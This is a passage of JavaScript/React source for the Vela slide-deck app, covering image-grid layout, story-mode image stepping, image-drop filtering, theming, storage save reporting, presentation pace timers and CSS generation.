        if (Math.abs(aspects[i] - aspects[j]) <= 0.02 * Math.min(aspects[i], aspects[j]) && Math.abs(w[i] - w[j]) > 0.02 * Math.max(w[i], w[j])) return false;
      }
    }
    return true;
  };
  let best = base, leadBest = null;
  const consider = (p, justified) => { const q = pack(p); if (q.area > base.area * 1.05 && q.area > best.area && (!justified || fair(p.rows))) best = q; };
  for (let c = 1; c <= Math.min(n, 6); c++) consider(uniform(c));
  // Justified rows only help a mixed set; equal aspects keep uniform cells.
  if (n <= 8 && Math.max(...aspects) > Math.min(...aspects) * 1.15) {
    for (let mask = 0; mask < (1 << (n - 1)); mask++) {
      const rows = [];
      let run = [0];
      for (let i = 1; i <= n; i++) {
        if (i === n || (mask >> (i - 1)) & 1) {
          const S = run.reduce((t, k) => t + aspects[k], 0);
          rows.push({ cells: run.map((k) => ({ i: k, f: aspects[k] / S })), gc: run.length - 1, hw: 1 / S });
          run = [i];
        } else run.push(i);
      }
      const plan = { rows, cols: Math.max(...rows.map((r) => r.cells.length)) };
      consider(plan, true);
      if (lead && aspects[0] < 1 && rows.length > 1 && rows[0].cells.length === 1) {
        const q = pack(plan);
        if ((!leadBest || q.area > leadBest.area) && fair(rows)) leadBest = q;
      }
    }
  }
  if (leadBest && best.rows[0].cells.length > 1 && leadBest.area >= best.area * IMAGE_LEAD_AREA_SHARE) return leadBest;
  return best;
}
// Column count of the chosen plan (the longest row).
function bestImageGridCols(aspects, boxW, boxH, gap, fallback) {
  return imageGridPlan(aspects, boxW, boxH, gap, fallback).cols;
}

// ━━━ Story images (present a slide's images one by one) ━━━━━━━━━━━━━━
// Pure helpers; no DOM. Story state is { k, zoomed }: k = 0..N is the last image
// visited (0 = overview grid), zoomed = that image is shown full size.
const PASTE_MAX_IMAGES = 10;
// Raster types accepted from an OS file drop. SVG is deliberately absent: an
// SVG file is active markup. The drop path stores a re-encoded image, or the
// original bytes of an animated GIF / WebP / APNG that passes animatedImageKeep
// (never SVG: the format comes from the magic bytes).
const IMAGE_DROP_MIME = new Set(["image/png", "image/apng", "image/jpeg", "image/gif", "image/webp", "image/avif", "image/bmp"]);
const IMAGE_DROP_MAX_BYTES = 25 * 1024 * 1024;
const IMAGE_DROP_MAX_FILES = 20;
const IMAGE_MAX_PIXELS = 40e6;

// Top-level image blocks that take part in story mode, in presentation order.
// idx is in the SlideContent index space: blocks[i] -> i, L[i] -> blocks.length+i,
// R[i] -> blocks.length+L.length+i. Grid-nested images are excluded. When
// `presenting`, hidden blocks are excluded (they are not drawn in Present).
function storyImageList(slide, presenting) {
  const out = [];
  if (!slide || typeof slide !== "object") return out;
  const blocks = Array.isArray(slide.blocks) ? slide.blocks : [];
  const L = Array.isArray(slide.L) ? slide.L : [];
  const R = Array.isArray(slide.R) ? slide.R : [];
  const add = (b, idx) => {
    if (!b || typeof b !== "object" || b.type !== "image") return;
    if (typeof b.src !== "string" || !b.src) return;
    if (presenting && b.hidden) return;
    out.push({ idx, src: b.src, alt: typeof b.alt === "string" ? b.alt : "" });
  };
  blocks.forEach((b, i) => add(b, i));
  // L/R columns are drawn only in the "cols" layout; elsewhere they are not on
  // the slide, so they must not become story steps or export pages.
  if (slide.layout === "cols") {
    L.forEach((b, i) => add(b, blocks.length + i));
    R.forEach((b, i) => add(b, blocks.length + L.length + i));
  }
  return out;
}
// Story is on only for an explicit `true` and at least two images.
function storyIsActive(slide, list) {
  return !!slide && slide.story === true && Array.isArray(list) && list.length >= 2;
}
// Entry state when Present lands on a story slide: forward -> overview grid,
// backward -> the last image visited with the grid showing (n = image count).
function storyEntry(dir, n) {
  return dir < 0 ? { k: n, zoomed: false } : { k: 0, zoomed: false };
}
// Next step. Returns the new state, or null to leave the slide.
function storyNext(s, n) {
  if (s.zoomed) return s.k < n ? { k: s.k + 1, zoomed: true } : { k: n, zoomed: false };
  return s.k < n ? { k: s.k + 1, zoomed: true } : null;
}
// Previous step. Returns the new state, or null to leave the slide.
function storyPrev(s, n) {
  if (s.zoomed) return s.k > 1 ? { k: s.k - 1, zoomed: true } : { k: 0, zoomed: false };
  return s.k >= 1 ? { k: s.k, zoomed: true } : null;
}
// Escape: zoom out when zoomed; otherwise null (not consumed).
function storyEsc(s) {
  return s.zoomed ? { k: s.k, zoomed: false } : null;
}
// Filter an OS file list to droppable raster images. Reads only f.type and
// f.size (never f.name). Order is kept; the count cap applies after the
// type/size filter. Returns { files, rejected } (rejected = count).
function imageDropFiles(fileList) {
  const all = fileList ? Array.prototype.slice.call(fileList) : [];
  const files = [];
  let rejected = 0;
  for (const f of all) {
    const okType = !!f && typeof f.type === "string" && IMAGE_DROP_MIME.has(f.type);
    const okSize = okType && typeof f.size === "number" && f.size >= 0 && f.size <= IMAGE_DROP_MAX_BYTES;
    if (okSize && files.length < IMAGE_DROP_MAX_FILES) files.push(f); else rejected++;
  }
  return { files, rejected };
}

// Deck-wide 1-based number of the slide at `index` of module `moduleId`, when
// that module's slide list is `slides`: the number the on-slide badge shows
// (visible slides only, all modules before it counted). Used by the image
// overflow notice ("on new slide N"). `slides` can differ from the module's
// list in `lanes` (a slide not yet inserted).
function deckSlideNumber(lanes, moduleId, slides, index) {
  let n = 0;
  for (const l of (lanes || [])) {
    for (const item of (l?.items || [])) {
      if (!item) continue;
      if (item.id === moduleId) {
        return n + (slides || []).slice(0, Math.max(0, index)).filter((s) => s && !s.hidden).length + 1;
      }
      n += (item.slides || []).filter((s) => s && !s.hidden).length;
    }
  }
  return index + 1;
}

// Bounded cache of image aspect ratios keyed by the (data:) src, filled by the
// slide renderer via imageAspect() so bestImageGridCols() has aspects to work with.
const IMAGE_ASPECT_CACHE = new Map();
function rememberImageAspect(src, aspect) {
  if (typeof src !== "string" || !(aspect > 0)) return;
  if (IMAGE_ASPECT_CACHE.size >= 256) IMAGE_ASPECT_CACHE.delete(IMAGE_ASPECT_CACHE.keys().next().value);
  IMAGE_ASPECT_CACHE.set(src, aspect);
}

// CR23: which split layouts the paste handler set itself. Keyed by the pasted
// image src; the value is the slide's layout signature right after that paste.
// A later paste re-evaluates the layout only when the slide still carries that
// exact signature (the user did not change it). Session memory only: after a
// reload a split is treated as the author's choice.
const PASTE_LAYOUT_OWNED = new Map();
const pasteLayoutSig = (s) => `${(s && s.layout) || "stack"}|${s && s.contentFlex != null ? s.contentFlex : ""}|${s && s.imageFlex != null ? s.imageFlex : ""}`;
function rememberPasteLayout(src, slide) {
  if (typeof src !== "string") return;
  if (PASTE_LAYOUT_OWNED.size >= 256) PASTE_LAYOUT_OWNED.delete(PASTE_LAYOUT_OWNED.keys().next().value);
  PASTE_LAYOUT_OWNED.set(src, pasteLayoutSig(slide));
}

// Rapid image pastes. Slides carry no id, so an async paste finds its target by
// object identity. Each applied paste records the slide object it produced as
// the successor of the slide it changed (or spilled over from), so a paste
// queued behind it follows the chain to the live slide instead of being dropped.
// An undo that restores the older object ends the chain there. WeakMap: session
// memory only, nothing is kept for slides that are gone.
const PASTE_SLIDE_SUCC = new WeakMap();
// The newest member of the target's successor chain that is still in `list`, or null.
function pasteResolveTarget(target, list) {
  if (!target || !Array.isArray(list)) return null;
  let best = list.includes(target) ? target : null;
  for (let x = target, k = 0; k < 512 && (x = PASTE_SLIDE_SUCC.get(x)); k++) if (list.includes(x)) best = x;
  return best;
}
// After a paste renders: link `from` to the new slide object whose last block is
// the pasted image (the one slide in `after` that was not in `before`).
function pasteRecordSuccessor(from, before, after, src) {
  if (!from || typeof from !== "object" || !Array.isArray(after)) return;
  const seen = new Set(before || []);
  const next = after.find((s) => s && !seen.has(s) && Array.isArray(s.blocks) && s.blocks.length && s.blocks[s.blocks.length - 1].src === src);
  if (next) PASTE_SLIDE_SUCC.set(from, next);
}

// ━━━ Status & Importance Meta ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const STATUSES = ["todo", "done", "signed-off"];
const STATUS_META = {
  todo: { label: "To Do", icon: "○", next: "done" },
  done: { label: "Done", icon: "●", next: "signed-off" },
  "signed-off": { label: "Signed Off", icon: "✦", next: "todo" },
};
const IMP = {
  must: { label: "Must", dot: "#ef4444" },
  should: { label: "Should", dot: "#f59e0b" },
  nice: { label: "Nice", dot: "#64748b" },
};

// ━━━ Themes ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const themes = {
  dark: {
    bg: "#060a14", bgPanel: "#0c1221", bgCard: "#111827", bgInput: "#0a0f1c",
    border: "#1a2540", borderLight: "#243050", accent: "#3B82F6", accentGlow: "rgba(59,130,246,0.12)",
    text: "#e2e8f0", textMuted: "#7a8ba4", textDim: "#4a5a72",
    green: "#10b981", purple: "#a78bfa", red: "#ef4444", amber: "#f59e0b",
    slideBg: "#0a0f1c", codeBg: "#0d1117", isDark: true,
  },
  light: {
    bg: "#f8fafc", bgPanel: "#ffffff", bgCard: "#ffffff", bgInput: "#f1f5f9",
    border: "#e2e8f0", borderLight: "#cbd5e1", accent: "#2563EB", accentGlow: "rgba(37,99,235,0.08)",
    text: "#0f172a", textMuted: "#64748b", textDim: "#94a3b8",
    green: "#059669", purple: "#7c3aed", red: "#ef4444", amber: "#d97706",
    slideBg: "#f1f5f9", codeBg: "#f1f5f9", isDark: false,
  },
};
let T = themes.dark;
const statusColor = (s) => ({ todo: T.textDim, done: T.green, "signed-off": T.purple }[s]);
const FONT = { display: "'Sora', sans-serif", body: "'DM Sans', sans-serif", mono: "'Space Mono', monospace" };

// Theme that one slide renders with: deck.theme, then slide.theme over it
// (per key). Gives { tokens, fonts }: tokens holds only the set keys (canonical
// hex, re-checked here so a value that skipped ingress cannot reach CSS); fonts
// always holds the three roles as font-family stacks (FONT for a role that is
// not set). Unknown font ids give the FONT default.
// A slide that sets its own bg / bgGradient / color (a deck from before themes)
// keeps its own palette: the deck colour tokens are not mixed into it (a deck
// muted or line colour made for a dark bg would be unreadable on its light bg).
// Deck fonts and the slide's own theme still apply.
function resolveSlideTheme(deckTheme, slide) {
  const sl = isPlainDeckObject(slide) ? slide : {};
  const d = isPlainDeckObject(deckTheme) ? deckTheme : {}, s = isPlainDeckObject(sl.theme) ? sl.theme : {};
  const ownPalette = !!(sl.bg || sl.bgGradient || sl.color);
  const tokens = {}, fonts = { ...FONT };
  for (const src of [d, s]) {
    const tk = isPlainDeckObject(src.tokens) && !(src === d && ownPalette) ? src.tokens : {}, fo = isPlainDeckObject(src.fonts) ? src.fonts : {};
    for (const k of THEME_TOKEN_KEYS) { const c = Object.prototype.hasOwnProperty.call(tk, k) ? themeHex(tk[k]) : ""; if (c) tokens[k] = c; }
    for (const k of THEME_FONT_ROLES) { const id = Object.prototype.hasOwnProperty.call(fo, k) ? fo[k] : null; if (typeof id === "string" && THEME_FONT_STACKS.has(id)) { fonts[k] = THEME_FONT_STACKS.get(id); if (k === "body") fonts.svg = fonts.body; } }
  }
  // `svg` (set above): the SVG diagram labels (funnel, cycle) keep Inter unless
  // a theme sets a body font; then they use it.
  return { tokens, fonts };
}

// Auto-generated module title card ("present card"). Shown as a virtual slide in
// presentation mode and exported to PDF so the deck exports exactly as presented.
function buildTitleCardSlide(item, lane, branding) {
  const accent = branding?.accentColor || T.accent;
  const slideCount = (item.slides || []).length;
  const totalTime = (item.slides || []).reduce((a, s) => a + (s.duration || 0), 0);
  const timeStr = totalTime > 0 ? `${Math.floor(totalTime / 60)}m ${totalTime % 60}s` : "";
  return {
    _virtual: true,
    bg: "linear-gradient(135deg, #f8fafc 0%, #e2e8f0 100%)",
    color: "#0f172a", accent,
    align: "center", verticalAlign: "center", padding: "60px 80px", gap: 20,
    blocks: [
      ...(lane ? [{ type: "badge", text: (lane.title || "").toUpperCase(), bg: accent + "18", color: accent, icon: "Layers" }] : []),
      { type: "heading", text: item.title, size: "4xl", color: "#0f172a" },
      ...(timeStr ? [{ type: "text", text: `${slideCount} slide${slideCount !== 1 ? "s" : ""} · ${timeStr}`, size: "lg", color: "#64748b" }] : [{ type: "text", text: `${slideCount} slide${slideCount !== 1 ? "s" : ""}`, size: "lg", color: "#64748b" }]),
      { type: "spacer", h: 8 },
    ],
    duration: 3,
  };
}

// ━━━ Vela Logo Icon ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
function VelaIcon({ size = 18, color }) {
  const c = color || T.accent;
  return <svg width={size} height={size} viewBox="0 0 24 24" fill="none" style={{ flexShrink: 0 }}>
    <path d="M12 2 L12 22" stroke={c} strokeWidth="1.5" strokeLinecap="round" />
    <path d="M12 3 Q20 8 14 18 L12 18 Z" fill={c} opacity="0.85" />
    <path d="M12 6 Q6 10 10 18 L12 18 Z" fill={c} opacity="0.4" />
    <path d="M8 22 L16 22" stroke={c} strokeWidth="1.5" strokeLinecap="round" />
  </svg>;
}
const BASE_SIZES = { xs: "0.85rem", sm: "0.95rem", md: "1.05rem", lg: "1.2rem", xl: "1.5rem", "2xl": "2rem", "3xl": "2.6rem", "4xl": "3.2rem" };

// ━━━ Style Factories & Helpers ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// saveKV resolves true when the host stored the value, false when it refused it
// (for example a deck over the host's size cap). A refusal is never silent: it
// fires "vela-save-failed" (detail.key), a later good write of that key fires
// "vela-save-ok", and App shows a notice until then.
const velaSaveEvent = (ok, key) => { try { window.dispatchEvent(new CustomEvent(ok ? "vela-save-ok" : "vela-save-failed", { detail: { key } })); } catch (_) { /* no window: nothing to tell */ } };
const VELA_SAVE_SEQ = new Map(); // storage key → number of its newest write
const saveKV = (k, v) => {
  // No host storage (offline harness, exported page): nothing to save, so not
  // a refusal and no notice.
  if (typeof window === "undefined" || !window.storage || typeof window.storage.set !== "function") return Promise.resolve(false);
  // Writes of one key can finish out of order (debounced saves overlap). Only
  // the newest write of a key reports: an older result must neither clear the
  // notice for a newer refusal nor raise one after a newer success.
  const seq = (VELA_SAVE_SEQ.get(k) || 0) + 1;
  VELA_SAVE_SEQ.set(k, seq);
  const latest = () => VELA_SAVE_SEQ.get(k) === seq;
  let write;
  try { write = Promise.resolve(window.storage.set(k, JSON.stringify(v))); } catch (e) { write = Promise.reject(e); }
  return write.then(() => { if (latest()) velaSaveEvent(true, k); return true; }, (e) => { dbg("Storage error:", e); if (latest()) velaSaveEvent(false, k); return false; });
};
// A deleted key cannot fail to save any more: clear its failure.
const delKV = (k) => window.storage.delete(k).then(() => { velaSaveEvent(true, k); }, (e) => { dbg("Storage delete error:", e); });
const extractSave = (s) => { const { chatLoading, fullscreen, lastDebug, _bootstrap, _deckEpoch, veraMode, teacherHistory, teacherLoading, reviewMode, commentsPanelOpen, ...rest } = s; if (rest.chatMessages) rest.chatMessages = rest.chatMessages.filter((m) => !m._system); return rest; };

// Distributed storage: master has items with metadata only (no slides)
const extractMaster = (s) => {
  const { chatLoading, fullscreen, lastDebug, _deckEpoch, ...rest } = s;
  return {
    ...rest,
    _version: 2,
    lanes: rest.lanes.map((l) => ({
      ...l,
      items: l.items.map(({ slides, ...meta }) => meta),
    })),
  };
};
// Collect all comments across items and slides, enriched with context
function collectComments(lanes, filter) {
  const results = [];
  for (const lane of lanes) {
    for (const item of lane.items) {
      for (const c of (item.comments || [])) {
        if (!filter || filter(c)) results.push({ ...c, itemId: item.id, itemTitle: item.title, laneTitle: lane.title, slideIndex: null });
      }
      for (let si = 0; si < (item.slides || []).length; si++) {
        for (const c of (item.slides[si].comments || [])) {
          if (!filter || filter(c)) results.push({ ...c, itemId: item.id, itemTitle: item.title, laneTitle: lane.title, slideIndex: si });
        }
      }
    }
  }
  return results;
}

// Format comments as structured markdown for agent consumption
function formatCommentsForAgent(lanes) {
  const open = collectComments(lanes, (c) => c.status === "open");
  if (open.length === 0) return "No open comments.";
  const grouped = {};
  for (const c of open) {
    const key = c.itemTitle;
    if (!grouped[key]) grouped[key] = [];
    grouped[key].push(c);
  }
  let md = `## Comments (${open.length} open)\n`;
  for (const [mod, comments] of Object.entries(grouped)) {
    md += `\n### Module: "${mod}"\n`;
    for (const c of comments) {
      const loc = c.slideIndex != null ? `Slide ${c.slideIndex + 1}` : "(module)";
      const anchor = c.anchor ? ` ["${c.anchor}"]` : "";
      md += `- ${loc}${anchor}: ${c.text}\n`;
    }
  }
  return md;
}

// All item IDs across all lanes
const allItemIds = (lanes) => { const ids = []; for (const l of lanes) for (const i of l.items) ids.push(i.id); return ids; };
// Find an item by id across lanes
const findItem = (lanes, id) => { for (const l of lanes) { const it = l.items.find((i) => i.id === id); if (it) return it; } return null; };
const fmtSize = (b) => b < 1024 ? `${b}B` : b < 1048576 ? `${(b / 1024).toFixed(1)}KB` : `${(b / 1048576).toFixed(2)}MB`;
const fmtTime = (s) => { if (!s || s <= 0) return ""; const h = Math.floor(s / 3600); const m = Math.floor((s % 3600) / 60); const sec = s % 60; if (h > 0) return m > 0 ? `${h}h ${m}m` : `${h}h`; if (m > 0) return sec > 0 ? `${m}m ${sec}s` : `${m}m`; return `${sec}s`; };
// Compact, minutes-only duration for the top header (leaves room for the slide
// count). Rounds to the nearest minute; anything >0 but under a minute shows "<1m".
const fmtTimeMin = (s) => { if (!s || s <= 0) return ""; const totalMin = Math.round(s / 60); if (totalMin <= 0) return "<1m"; const h = Math.floor(totalMin / 60); const m = totalMin % 60; if (h > 0) return m > 0 ? `${h}h ${m}m` : `${h}h`; return `${m}m`; };
// Slide visibility helpers (CR: hide/unhide slides). Hidden slides are excluded
// from presentation counts, totals, and presenter navigation, but remain in the
// editor list so they can be unhidden.
const visibleSlides = (slides) => (slides || []).filter((s) => !(s && s.hidden));
const sumDurations = (slides) => (slides || []).reduce((s, sl) => s + (sl.duration || 0), 0);
const sumVisibleDurations = (slides) => visibleSlides(slides).reduce((s, sl) => s + (sl.duration || 0), 0);
// ━━━ Session end: pure pace helpers (v13.80) ━━━━━━━━━━━━━━━━━━━━━━━━
// All inputs are numbers from sanitizeSession / code; outputs are numbers, static
// colour keys and code-built strings only. Every helper is total: no throw and no
// NaN/Infinity output for any input (the UI writes these into text and CSS %).
// Live session: sanitized and not stale (now <= end + 3 h). Else null.
const liveSession = (session, now) => { const s = sanitizeSession(session); return s && typeof now === "number" && now <= s.end + SESSION_STALE_MS ? s : null; };

// Present pace sequence: entries { s, num, itemId, rawIdx } in Present order.
// num = 1-based global visible slide number over ALL lanes (the "Slide i / N"
// numbering). An entry is in the sequence when the slide is not hidden AND its
// lane is not collapsed or holds the item `keepItemId` (Present navigation
// skips collapsed lanes, so their slides are not remaining work).
// `seq.before` (Map itemId -> count of entries before that item) lets
// sessionSeqIndex place an item that has no entry.
const presentSequence = (lanes, keepItemId) => {
  const out = [], before = new Map();
  let num = 0;
  for (const l of (Array.isArray(lanes) ? lanes : [])) {
    const items = l && Array.isArray(l.items) ? l.items : [];
    const keep = !(l && l.collapsed) || (keepItemId != null && items.some((it) => it && it.id === keepItemId));
    for (const it of items) {
      if (!it) continue;
      if (!before.has(it.id)) before.set(it.id, out.length);
      const slides = Array.isArray(it.slides) ? it.slides : [];
      for (let r = 0; r < slides.length; r++) {
        const s = slides[r];
        if (!s || s.hidden) continue;
        num++;
        if (keep) out.push({ s, num, itemId: it.id, rawIdx: r });
      }
    }
  }
  out.before = before;
  return out;
};

// Index into seq for the slide at raw index `rawIdx` (Present index minus the
// title-card offset) of item `itemId`: the item's entry with the largest
// rawIdx <= rawIdx; else the item's first entry (title card); else, for an item
// with no entry, the count of entries before it. Clamped to [0, len - 1]; 0 for
// an empty sequence or an unknown item.
function sessionSeqIndex(seq, itemId, rawIdx) {
  const n = Array.isArray(seq) ? seq.length : 0;
  if (!n) return 0;
  const r = typeof rawIdx === "number" && !Number.isNaN(rawIdx) ? rawIdx : 0;
  let best = -1, first = -1;
  for (let k = 0; k < n; k++) {
    const e = seq[k];
    if (!e || e.itemId !== itemId) continue;
    if (first < 0) first = k;
    if (e.rawIdx <= r) best = k;
  }
  if (best >= 0) return best;
  if (first >= 0) return first;
  const b = seq.before instanceof Map ? seq.before.get(itemId) : undefined;
  return Number.isSafeInteger(b) ? Math.max(0, Math.min(n - 1, b)) : 0;
}

// Per-slide estimate (s). A usable duration: finite number, > 0, capped at 86400.
// Missing -> average of usable ones; none usable -> 60.
const sessionEstimates = (seq) => {
  const list = Array.isArray(seq) ? seq : [];
  const ok = (d) => typeof d === "number" && Number.isFinite(d) && d > 0;
  const dur = (e) => (e && e.s ? e.s.duration : undefined);
  const have = list.filter((e) => ok(dur(e))).map((e) => Math.min(dur(e), 86400));
  const avg = have.length ? have.reduce((a, b) => a + b, 0) / have.length : 60;
  let estimated = 0;
  const est = list.map((e) => { const d = dur(e); if (ok(d)) return Math.min(d, 86400); estimated++; return avg; });
  return { est, total: est.reduce((a, b) => a + b, 0), estimated };
};

const SESSION_PACE_COLORS = { green: "#22c55e", white: "#f8fafc", amber: "#f59e0b", red: "#ef4444" }; // static, code-authored

const pad2 = (n) => String(n).padStart(2, "0");
const fmtClock = (ms) => { if (typeof ms !== "number" || !Number.isFinite(ms)) return "--:--"; const d = new Date(ms); if (Number.isNaN(d.getTime())) return "--:--"; return `${pad2(d.getHours())}:${pad2(d.getMinutes())}`; }; // local 24 h
const fmtCountdown = (sec) => { const s = Math.max(0, Math.floor(typeof sec === "number" && Number.isFinite(sec) ? sec : 0)); const h = Math.floor(s / 3600), m = Math.floor((s % 3600) / 60), r = s % 60; return h > 0 ? `${h}:${pad2(m)}:${pad2(r)}` : `${m}:${pad2(r)}`; };

// Seconds on the current slide that count as presenting time: from the later
// of the slide entry and the session start (waiting on the slide before the
// start is not presenting time, so it must not reduce "need"). Never NaN or < 0.
function sessionOnSlideSec(nowMs, enterAt, session) {
  if (typeof nowMs !== "number" || !Number.isFinite(nowMs)) return 0;
  const enter = typeof enterAt === "number" && Number.isFinite(enterAt) ? enterAt : -Infinity;
  const ses = session && typeof session.start === "number" && Number.isFinite(session.start) ? session.start : -Infinity;
  const from = Math.max(enter, ses);
  return Number.isFinite(from) ? Math.max(0, (nowMs - from) / 1000) : 0;
}

// Pace for seq position `idx` (0-based, clamped), `onSlideSec` on the current
// slide, a session and `now` (ms). Returns null for an invalid session. The total
// is recomputed from the (finite, capped) estimates, so no field can be NaN.
// shouldIdx: 0-based index into seq where the speaker should be now.
function computeSessionPace(estimates, idx, onSlideSec, session, now) {
  const ses = sanitizeSession(session);
  if (!ses) return null;
  const fin = (x, d) => (typeof x === "number" && Number.isFinite(x) ? x : d);
  const est = (estimates && Array.isArray(estimates.est) ? estimates.est : []).map((x) => Math.min(86400, Math.max(0, fin(x, 0))));
  const total = est.reduce((a, b) => a + b, 0);
  const N = est.length, i = Math.max(0, Math.min(Math.max(0, N - 1), Math.trunc(fin(idx, 0))));
  const t0 = fin(now, ses.start);
  const onS = typeof onSlideSec === "number" && onSlideSec > 0 ? onSlideSec : 0; // NaN/negative -> 0; Infinity -> slide done
  const lenSec = (ses.end - ses.start) / 1000;
  const before = t0 < ses.start, over = t0 > ses.end;
  const have = before ? lenSec : (ses.end - t0) / 1000;               // < 0 when over
  let need = N ? Math.max(0, est[i] - onS) : 0;
  for (let k = i + 1; k < N; k++) need += est[k];
  const delta = have - need;
  const paceKey = over ? "red" : delta > 60 ? "green" : delta >= -60 ? "white" : delta >= -180 ? "amber" : "red";
  const verdict = over ? `+${fmtCountdown((t0 - ses.end) / 1000)} over · wrap up`
    : before ? `starts in ${fmtCountdown((ses.start - t0) / 1000)}`
    : delta > 60 ? `${fmtCountdown(delta)} ahead · you can slow down`
    : delta >= -60 ? "on pace" : `${fmtCountdown(-delta)} behind · speed up`;
  const elapsedFrac = before ? 0 : Math.min(1, (t0 - ses.start) / (ses.end - ses.start));
  const timeLeftSec = over ? (t0 - ses.end) / 1000 : have;            // counts UP when over
  const timeLeftKey = over || (!before && have <= 300) ? "red" : elapsedFrac >= 0.75 ? "amber" : "white";
  const clamp01 = (x) => (Number.isFinite(x) ? Math.max(0, Math.min(1, x)) : 0);
  const shouldFrac = total > 0 ? clamp01((total - have) / total) : 0; // fill end
  const youFrac = total > 0 ? clamp01((total - need) / total) : 0;    // white tick
  const t = Math.max(0, Math.min(total, total - have));
  let shouldIdx = Math.max(0, N - 1), cum = 0;
  for (let k = 0; k < N; k++) { cum += est[k]; if (cum > t) { shouldIdx = k; break; } }
  return { need, have, delta, before, over, paceKey, verdict, timeLeftSec, timeLeftKey, elapsedFrac, shouldFrac, youFrac, shouldIdx };
}

// Pace bar geometry, shared by the fullscreen edge bar and the Presenter View
// pace track. Percent numbers (0..100, 2 decimals), never NaN. base = neutral
// fill 0..lo; gap = lo..hi in the pace colour (the lead when ahead, the lag
// when behind; the renderer gives it a minimum width, so the colour always
// shows); you / should = tick positions. Over: the whole bar is red.
// key is always a SESSION_PACE_COLORS key (static colour lookup only).
const sessionBarGeom = (pace) => {
  if (!pace || typeof pace !== "object") return null;
  const pct = (f) => Math.round((typeof f === "number" && Number.isFinite(f) ? Math.max(0, Math.min(1, f)) : 0) * 10000) / 100;
  const you = pct(pace.youFrac), should = pct(pace.shouldFrac);
  if (pace.over === true) return { over: true, key: "red", lo: 0, hi: 100, gap: 100, you, should };
  const key = Object.prototype.hasOwnProperty.call(SESSION_PACE_COLORS, pace.paceKey) ? pace.paceKey : "white";
  const lo = Math.min(you, should), hi = Math.max(you, should);
  return { over: false, key, lo, hi, gap: Math.round((hi - lo) * 100) / 100, you, should };
};

// Dialog: "HH:MM" strings (input type=time) -> { start, end } or null.
// Start on the local date of `base`; end <= start (time of day) -> next day.
// With `now`: a session that is all in the past (end <= now) moves forward by
// one calendar day. new Date(y, m, d+1, hh, mm) keeps local wall time across DST.
const SESSION_HHMM = /^([01]\d|2[0-3]):([0-5]\d)$/;
function resolveSessionTimes(startHHMM, endHHMM, base, now) {
  const a = SESSION_HHMM.exec(typeof startHHMM === "string" ? startHHMM : ""), b = SESSION_HHMM.exec(typeof endHHMM === "string" ? endHHMM : "");
  if (!a || !b) return null;
  const d = new Date(base), sh = +a[1], sm = +a[2], eh = +b[1], em = +b[2];
  const next = eh * 60 + em <= sh * 60 + sm ? 1 : 0;
  const at = (k) => ({
    start: new Date(d.getFullYear(), d.getMonth(), d.getDate() + k, sh, sm).getTime(),
    end: new Date(d.getFullYear(), d.getMonth(), d.getDate() + k + next, eh, em).getTime(),
  });
  let r = at(0);
  if (typeof now === "number" && Number.isFinite(now) && r.end <= now) r = at(1);
  return sanitizeSession(r);   // enforces 1 min .. 24 h, rejects NaN
}
// Dialog base date: the start date of the stored LIVE session, else today.
const sessionDialogBase = (live, now) => (live && typeof live.start === "number" && Number.isFinite(live.start) ? live.start : now);
// Dialog Set: null | { keep, session }. When the fields still name the stored
// LIVE session (to the minute, before the day shift), keep it as it is
// (keep: true, no state change), so a session in overtime does not move to
// tomorrow on a Set with no change. Else resolveSessionTimes with `now`.
function resolveSessionDialogSet(startHHMM, endHHMM, base, now, live) {
  const r = resolveSessionTimes(startHHMM, endHHMM, base);
  if (!r) return null;
  const ses = sanitizeSession(live);
  const toMin = (ms) => Math.floor(ms / 60000) * 60000;
  if (ses && r.start === toMin(ses.start) && r.end === toMin(ses.end)) return { keep: true, session: ses };
  const s = resolveSessionTimes(startHHMM, endHHMM, base, now);
  return s ? { keep: false, session: s } : null;
}
const S = {
  btn: (o = {}) => ({ padding: "3px 8px", fontSize: 10, fontFamily: FONT.mono, fontWeight: 700, background: "transparent", border: `1px solid ${T.border}`, borderRadius: 3, color: T.textDim, cursor: "pointer", ...o }),
  primaryBtn: (o = {}) => ({ padding: "4px 10px", fontSize: 10, fontFamily: FONT.mono, fontWeight: 700, background: T.accent, color: "#fff", border: "none", borderRadius: 3, cursor: "pointer", ...o }),
  cancelBtn: (o = {}) => ({ padding: "4px 8px", fontSize: 10, background: "transparent", color: T.textDim, border: `1px solid ${T.border}`, borderRadius: 3, cursor: "pointer", ...o }),
  input: (o = {}) => ({ flex: 1, padding: "4px 8px", fontSize: 12, fontFamily: FONT.body, background: T.bgInput, border: `1px solid ${T.border}`, borderRadius: 3, color: T.text, outline: "none", ...o }),
  panel: (o = {}) => ({ borderBottom: `1px solid ${T.border}`, background: T.bgPanel, ...o }),
};

// ━━━ CSS Generator ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
const getCss = () => `
@import url('https://fonts.googleapis.com/css2?family=Sora:wght@400;500;600;700;800&family=DM+Sans:wght@400;500;600;700&family=Space+Mono:wght@400;700&family=Inter:wght@400;500;600;700&family=Plus+Jakarta+Sans:wght@400;500;600;700;800&family=Space+Grotesk:wght@400;500;600;700&family=Fraunces:wght@400;600;700;800&family=JetBrains+Mono:wght@400;700&display=swap');
*{box-sizing:border-box;margin:0;padding:0}
@keyframes spin{from{transform:rotate(0deg)}to{transform:rotate(360deg)}}
@keyframes pulse{0%,100%{opacity:0.4;transform:scale(1)}50%{opacity:1;transform:scale(1.15)}}
@keyframes loading-bar{0%{transform:translateX(-100%)}50%{transform:translateX(60%)}100%{transform:translateX(-100%)}}
::-webkit-scrollbar{width:5px} ::-webkit-scrollbar-track{background:transparent} ::-webkit-scrollbar-thumb{background:${T.border};border-radius:3px}
.vela-wide-scroll::-webkit-scrollbar{width:10px} .vela-wide-scroll::-webkit-scrollbar-thumb{background:${T.textDim};border-radius:5px}
.concept-row{transition:all .15s;cursor:pointer} .concept-row:hover{background:${T.accentGlow}!important} .concept-row.selected{background:${T.accent}18!important;border-left-color:${T.accent}!important}
.status-btn{cursor:pointer;transition:transform .15s} .status-btn:hover{transform:scale(1.3)}
